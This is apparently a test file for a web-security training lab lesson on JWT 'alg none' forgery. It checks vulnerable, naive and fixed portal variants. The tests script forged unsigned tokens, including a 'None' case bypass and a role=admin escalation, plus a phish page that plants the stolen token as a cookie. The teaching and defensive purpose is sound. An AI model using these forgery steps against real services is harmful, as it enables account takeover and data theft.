import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, closeTraceCursors, demoFences, getPage, inAttacker, portalBase, resetA02Portal, traceCursor } from "./helpers.ts";

// jwt-alg-none: the portal's token API reads a token's own header to pick the check. Vulnerable has a check
// for "none" that accepts anything, Naive refuses "none" but looks the check up lower-cased ("None" passes),
// Fixed is jose with algorithms: ["HS256"]. The attacker forges the token with jwt.py and stashes it with
// use-cookie.py; the collector's phish/use-cookie-<variant> page puts it in the Try it console (the Victim pane).

const ID = "jwt-alg-none";
const LESSON = "A02/jwt/alg-none.md";
type Mode = "vulnerable" | "naive" | "fixed";
const MODES: Mode[] = ["vulnerable", "naive", "fixed"];
const ANNA = { user: "anna.berg", secret: "midsommar-pole-7" }; // secret-scan:allow
const ADMIN = { user: "admin", secret: "nordvik-admin-demo-only" }; // secret-scan:allow
const COOKIE = "nordvik_try_token";
const stash = (mode: Mode) => `/opt/tools/use-cookie.py ${ID}/${mode}`;
const forge = (alg: string, ...claims: string[]) => `/opt/tools/jwt.py forge --alg ${alg} ${claims.join(" ")}`.trim();
// Newest first, as the portal lists them.
const ERIK = ["NV-2021-0187", "NV-2021-0144", "NV-2021-0101"];
const ANNAS = ["NV-2021-0205", "NV-2021-0192", "NV-2021-0159", "NV-2021-0102"];

beforeEach(resetA02Portal);
afterEach(() => closeTraceCursors());

const attacker = async (...lines: string[]) => {
  const r = await inAttacker(lines);
  return { code: r.code, out: r.stdout.trim(), err: r.stderr.trim() };
};
/** A token as the attacker's own tool prints it. */
async function token(command: string): Promise<string> {
  const r = await attacker(command);
  assert.equal(r.code, 0, r.err);
  return r.out;
}
const api = (mode: Mode, path: string, bearer?: string) =>
  fetch(`${portalBase(ID, mode)}/api/v2/${path}`, { headers: bearer === undefined ? {} : { authorization: `Bearer ${bearer}` } }).then(async (r) => ({ status: r.status, text: await r.text() }));
const numbers = (text: string): string[] => (JSON.parse(text) as { invoices: Array<{ number: string }> }).invoices.map((i) => i.number);
const REFUSED = '{"error":"invalid token"}';

/** The Victim pane's side: the attacker's page sets the stashed token, and the console it lands on holds it. */
async function land(mode: Mode): Promise<string> {
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie-${ID}/${mode}`, { redirect: "manual" });
  assert.equal(page.status, 303, `${mode}: something is stashed`);
  const set = page.headers.getSetCookie()[0]!;
  assert.match(set, new RegExp(`^${COOKIE}=[A-Za-z0-9_.-]+; Path=/v/${ID}/${mode}/; HttpOnly; SameSite=Lax$`));
  assert.equal(page.headers.get("location"), `${ORIGINS.portal}/v/${ID}/${mode}/api`);
  const value = set.split(";")[0]!.slice(COOKIE.length + 1);
  const console = await getPage(page.headers.get("location")!, `${COOKIE}=${value}`);
  assert.equal(console.status, 200);
  assert.ok(console.text.includes(`name="token"`), "the console's token field is named, so the guide can type into it");
  assert.ok(console.text.includes(value), "the token is in the console's field");
  return value;
}
const header = (t: string) => JSON.parse(Buffer.from(t.split(".")[0]!, "base64url").toString()) as { alg: string; typ?: string };

test("the lesson's fences are the ones these tests replay", async () => {
  assert.deepEqual(await demoFences(LESSON), [
    `${forge("none", "sub=erik.lund")} | ${stash("vulnerable")}`,
    `${forge("none", "sub=erik.lund")} | ${stash("naive")}`,
    `${forge("None", "sub=erik.lund")} | ${stash("naive")}`,
    `${forge("None", "sub=erik.lund")} | ${stash("fixed")}`,
  ]);
  assert.deepEqual(await demoFences(LESSON, "victim"), [ANNA.user, ANNA.secret, ANNA.user, ANNA.secret]);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), Array(4).fill(`phish/use-cookie-${ID}`));
});

test("Anna's own token decodes to HS256, anna.berg and customer, in every mode (the What step)", async () => {
  for (const mode of MODES) {
    const r = await fetch(`${portalBase(ID, mode)}/api/v2/token`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ username: ANNA.user, password: ANNA.secret }) });
    assert.equal(r.status, 200, mode);
    const t = ((await r.json()) as { token: string }).token;
    assert.equal(header(t).alg, "HS256", mode);
    const claims = JSON.parse(Buffer.from(t.split(".")[1]!, "base64url").toString()) as Record<string, unknown>;
    assert.equal(claims["sub"], ANNA.user);
    assert.equal(claims["role"], "customer");
    assert.deepEqual(numbers((await api(mode, "invoices", t)).text), ANNAS, `${mode}: her own invoices`);
  }
});

test("vulnerable: an unsigned alg none token for erik.lund reads Erik's invoices in the console", async () => {
  const trace = await traceCursor(ID, "portal", "vulnerable");
  const forged = await token(forge("none", "sub=erik.lund"));
  assert.deepEqual(header(forged), { alg: "none", typ: "JWT" });
  assert.equal(forged.split(".")[2], "", "no signature at all");
  const run = await attacker(`${forge("none", "sub=erik.lund")} | ${stash("vulnerable")}`);
  assert.equal(run.code, 0, run.err);
  const landed = await land("vulnerable");
  assert.deepEqual(header(landed), { alg: "none", typ: "JWT" });
  assert.equal(JSON.parse(Buffer.from(landed.split(".")[1]!, "base64url").toString()).sub, "erik.lund");
  const own = await api("vulnerable", "invoices", landed);
  assert.equal(own.status, 200, own.text);
  assert.deepEqual(numbers(own.text), ERIK);
  await trace.next((e) => e["kind"] === "sql" && String(e["detail"]).includes('-- params: ["erik.lund"]'));
  const customers = await api("vulnerable", "admin/customers", landed);
  assert.equal(customers.status, 403);
  assert.equal(customers.text, '{"error":"admins only"}');
});

test("vulnerable: the same forge with role=admin lists every customer", async () => {
  const t = await token(forge("none", "sub=admin", "role=admin"));
  const r = await api("vulnerable", "admin/customers", t);
  assert.equal(r.status, 200, r.text);
  assert.match(r.text, /erik\.lund@nordvik\.example/);
});

test("vulnerable: a token with no signature or an unknown algorithm is refused unless it says none", async () => {
  const signed = await token(`/opt/tools/jwt.py sign --secret not-the-key sub=erik.lund`);
  assert.equal((await api("vulnerable", "invoices", signed)).status, 401, "wrong key");
  assert.equal((await api("vulnerable", "invoices", await token(forge("NONE", "sub=erik.lund")))).status, 401, "NONE has no check");
});

test("naive: alg none is refused with the one 401 body, None and NONE read Erik's invoices", async () => {
  const none = await api("naive", "invoices", await token(forge("none", "sub=erik.lund")));
  assert.equal(none.status, 401);
  assert.equal(none.text, REFUSED);
  const run = await attacker(`${forge("none", "sub=erik.lund")} | ${stash("naive")}`);
  assert.equal(run.code, 0, run.err);
  assert.equal((await api("naive", "invoices", await land("naive"))).text, REFUSED, "the console's call is refused too");
  const trace = await traceCursor(ID, "portal", "naive");
  const capital = await attacker(`${forge("None", "sub=erik.lund")} | ${stash("naive")}`);
  assert.equal(capital.code, 0, capital.err);
  const t = await land("naive");
  assert.equal(header(t).alg, "None");
  const ok = await api("naive", "invoices", t);
  assert.equal(ok.status, 200, ok.text);
  assert.deepEqual(numbers(ok.text), ERIK);
  await trace.next((e) => e["kind"] === "sql" && String(e["detail"]).includes('-- params: ["erik.lund"]'));
  assert.deepEqual(numbers((await api("naive", "invoices", await token(forge("NONE", "sub=erik.lund")))).text), ERIK);
});

test("fixed: none, None and NONE are all refused, and the page that lands them shows no invoices", async () => {
  for (const alg of ["none", "None", "NONE"]) {
    const t = await token(forge(alg, "sub=erik.lund"));
    const r = await api("fixed", "invoices", t);
    assert.equal(r.status, 401, alg);
    assert.equal(r.text, REFUSED, alg);
    assert.equal((await api("fixed", "admin/customers", await token(forge(alg, "sub=admin", "role=admin")))).status, 401, `${alg} as admin`);
  }
  const run = await attacker(`${forge("None", "sub=erik.lund")} | ${stash("fixed")}`);
  assert.equal(run.code, 0, run.err);
  assert.equal((await api("fixed", "invoices", await land("fixed"))).text, REFUSED);
});

test("fixed: the legitimate flow still works for a customer and for an admin", async () => {
  for (const who of [ANNA, ADMIN]) {
    const r = await fetch(`${portalBase(ID, "fixed")}/api/v2/token`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ username: who.user, password: who.secret }) });
    assert.equal(r.status, 200);
    const t = ((await r.json()) as { token: string }).token;
    const mine = await api("fixed", "invoices", t);
    assert.equal(mine.status, 200, mine.text);
    if (who === ANNA) {
      assert.deepEqual(numbers(mine.text), ANNAS);
      assert.equal((await api("fixed", "admin/customers", t)).status, 403);
    } else {
      assert.match((await api("fixed", "admin/customers", t)).text, /erik\.lund@nordvik\.example/);
    }
  }
});

test("an expired forged token is refused in every mode, even where its algorithm passes", async () => {
  const [vuln, naive] = [await token(forge("none", "sub=erik.lund", "exp=1")), await token(forge("None", "sub=erik.lund", "exp=1"))];
  assert.equal((await api("vulnerable", "invoices", vuln)).status, 401);
  assert.equal((await api("naive", "invoices", naive)).status, 401);
  assert.equal((await api("fixed", "invoices", naive)).status, 401);
  // and the same tokens without the expiry trick are the ones that work
  assert.equal((await api("vulnerable", "invoices", await token(forge("none", "sub=erik.lund")))).status, 200);
});

test("Review Focus 2: two parts, four parts and a non-JSON header answer 401 in every mode", async () => {
  const good = await token(forge("none", "sub=erik.lund"));
  const [h, p] = good.split(".");
  const junk = [`${h}.${p}`, `${h}.${p}..`, `${Buffer.from("not json").toString("base64url")}.${p}.`, "a.b.c", "...", "Bearer"];
  for (const mode of MODES) {
    for (const t of junk) {
      const r = await api(mode, "invoices", t);
      assert.equal(r.status, 401, `${mode}: ${t.slice(0, 24)}`);
      assert.equal(r.text, REFUSED, mode);
    }
  }
});

test("Review Focus 2: a 10 KB token is refused in every mode (400 at the gateway, 401 from the portal itself)", async () => {
  const [h, p] = (await token(forge("none", "sub=erik.lund"))).split(".");
  const big = `${h}.${p}.${"A".repeat(10_000)}`;
  for (const mode of MODES) {
    assert.equal((await api(mode, "invoices", big)).status, 400, `${mode}: the gateway refuses the long header line`);
    const r = await attacker(`curl -s -w ' %{http_code}' -H "Authorization: Bearer ${big}" http://10.68.0.12:3000/v/${ID}/${mode}/api/v2/invoices`);
    assert.equal(r.out, `${REFUSED} 401`, mode);
  }
});
